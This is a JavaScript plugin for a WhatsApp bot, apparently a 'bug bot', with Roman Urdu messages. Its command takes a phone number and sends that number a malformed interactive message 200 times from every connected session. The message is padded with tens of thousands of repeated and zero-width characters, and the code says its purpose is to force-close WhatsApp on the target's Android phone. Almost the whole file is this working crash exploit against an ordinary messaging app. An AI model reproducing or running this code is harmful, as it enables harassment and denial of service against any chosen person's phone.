// plugins/rizofuckyou.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');
const chalk = require('chalk');

function getActiveSockets() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        return global.activeSockets;
    }
    return new Map();
}

function getConnected() {
    const out = [];
    for (const [num, sock] of getActiveSockets().entries()) {
        if (sock && sock.user && typeof sock.relayMessage === 'function') {
            out.push({ number: num, sock });
        }
    }
    return out;
}

// ===========================================================
// ORIGINAL CallOldXT — Losfc command ka payload
// ===========================================================
async function CallOldXT(sock, target) {
    try {
        await sock.relayMessage(target, {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        header: {
                            title: '\u0070'.repeat(50000),
                            subtitle: '\x10'.repeat(50000),
                            bloksWidget: {
                                uuid: '\u200B'.repeat(50000),
                                data: '['.repeat(50001),
                                type: '\u200F'.repeat(50000),
                                fallback: '\u200D'.repeat(50000)
                            }
                        },
                        body: { text: '\u000F' },
                        nativeFlowMessage: {
                            buttons: '['.repeat(50000)
                        }
                    }
                }
            }
        }, {
            participant: true,
            noSelfSync: true
        });

        await sock.relayMessage(target, {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        title: '\u0000',
                        body: {
                            text: '\uFFFF'
                        },
                        nativeFlowMessage: {
                            buttons: '\t'.repeat(20000)
                        }
                    }
                },
                participant: target
            }
        }, {});
    } catch (e) {
        throw e;
    }
}

// ===========================================================
// COMMAND: .rizofuckyou <number>
// ===========================================================
cmd({
    pattern: 'rizofuckyou',
    alias: ['losfc', 'rfuck', 'rizofc'],
    desc: 'Force close android invisible — 200 baar payload blast saare sessions se',
    category: 'crash',
    react: '💥',
    use: '.rizofuckyou 923XXXXXXXXX',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;

    if (!isOwner) {
        return reply('⛔ Yeh command sirf owner ke liye hai.');
    }

    const q = args[0];
    if (!q) return reply(`🪧 ☇ Format: .rizofuckyou 923XXXXXXXXX`);

    const phone = q.replace(/[^0-9]/g, '');
    if (!phone || phone.length < 10 || phone.length > 15) {
        return reply('❌ ☇ Number valid nahi hai');
    }

    const target = phone + '@s.whatsapp.net';
    const sessions = getConnected();

    if (sessions.length === 0) {
        return reply('❌ ☇ Koi bhi session connected nahi hai.');
    }

    const fullCaption = `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝗥𝗜𝗭𝗢 𝗫 𝗭𝗔𝗜𝗡𝗨 𝗕𝗨𝗚 𝗕𝗢𝗧
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Force close android can spam
┊々 Status: Success</code></pre>

<b>NOTE: KISI MASOOM BANDE KO BUG NA KARNA (ASAL BUG)</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Meaning: Allah chahta hai tumhare liye aasani, aur nahi chahta tumhare liye mushkil.</blockquote>`;

    try {
        await conn.sendMessage(from, {
            image: { url: 'https://files.catbox.moe/i64ncr.mp4' },
            caption: fullCaption,
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [[
                    { text: 'Check ⵢ Target', url: `https://wa.me/${q}`, style: 'primary' }
                ]]
            }
        }, { quoted: mek });

        // Har session se 200 baar payload blast
        const LOOP_COUNT = 200;
        let ok = 0;
        let fail = 0;

        (async () => {
            for (let i = 0; i < LOOP_COUNT; i++) {
                await Promise.allSettled(sessions.map(async ({ sock, number }) => {
                    try {
                        await CallOldXT(sock, target);
                        ok++;
                    } catch (e) {
                        fail++;
                    }
                }));
                await delay(400);
            }
            console.log(chalk.green(`✅ rizofuckyou done — OK: ${ok}, FAIL: ${fail}`));
        })();

        console.log(chalk.green(`🚀 rizofuckyou started → ${target} × ${sessions.length} session(s) × ${LOOP_COUNT} loops`));
    } catch (err) {
        console.error('rizofuckyou error:', err);
        await reply(`❌ Error: ${err.message}`);
    }
});